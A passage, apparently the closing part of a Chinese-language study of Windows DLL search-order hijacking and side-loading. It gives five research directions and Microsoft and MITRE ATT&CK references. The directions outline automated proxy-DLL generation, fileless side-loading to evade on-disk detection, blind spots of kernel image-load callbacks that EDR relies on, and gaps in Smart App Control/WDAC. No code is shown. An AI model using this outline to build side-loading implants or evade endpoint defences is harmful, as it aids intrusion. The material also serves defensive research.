1. **全自动导出对齐**：用 `pefile` 解析原 DLL 的导出表（名称+序号+转发），自动生成 `.def` 与转发壳，把「手工 dumpbin + 手抄」变成一条命令，这是规模化复现的关键。
2. **catalog 取证**：解析 `CatRoot\{F750E6C3-38EE-11D1-85E5-00C04FC295EE}` 下的 `.cat`，建立「哈希→签名者」索引，才能在没有 PE 文件时判断「这个哈希本该由谁签」。
3. **无文件侧加载**：研究 COM `InprocServer32` 指向内存映射文件、或借助 `.local`/SxS 清单改变解析，配合内存扫描对抗落地检测。
4. **内核加载回调的绕过面**：`PsSetLoadImageNotifyRoutine` 是必经点，但其回调在模块映射完成、初始化未完成时触发；研究「回调看到的信息」与「最终生效模块」的差异，可解释为何部分 EDR 只看回调会漏。
5. **Windows 11 Smart App Control / WDAC 的边界**：未签名 DLL 在哪些宿主、哪些路径下仍允许加载，是与当前主流环境对抗的核心变量，需按版本实测。

## 参考来源

- [Microsoft Learn — Dynamic-Link Library Search Order](https://learn.microsoft.com/en-us/windows/win32/dlls/dynamic-link-library-search-order) （访问于 2026-12-13）
- [Microsoft Learn — SetDefaultDllDirectories](https://learn.microsoft.com/en-us/windows/win32/api/libloaderapi/nf-libloaderapi-setdefaultdlldirectories) （访问于 2026-12-13）
- [Microsoft Learn — LoadLibraryExW](https://learn.microsoft.com/en-us/windows/win32/api/libloaderapi/nf-libloaderapi-loadlibraryexw) （访问于 2026-12-13）
- [MITRE ATT&CK — T1574.001 DLL Search Order Hijacking](https://attack.mitre.org/techniques/T1574/001/) （访问于 2026-12-13）
- [MITRE ATT&CK — T1574.002 DLL Side-Loading](https://attack.mitre.org/techniques/T1574/002/) （访问于 2026-12-13）
- [Microsoft Learn — Example C Program: Verifying the Signature of a PE File](https://learn.microsoft.com/en-us/windows/win32/seccrypto/example-c-program--verifying-the-signature-of-a-pe-file) （访问于 2026-12-13）
- [Microsoft Learn — Catalog Files and Digital Signatures](https://learn.microsoft.com/en-us/windows-hardware/drivers/install/catalog-files) （访问于 2026-12-13）
- [Microsoft Learn — Sysmon](https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon) （访问于 2026-12-13）
- [Microsoft Learn — Sigcheck](https://learn.microsoft.com/en-us/sysinternals/downloads/sigcheck) （访问于 2026-12-13）
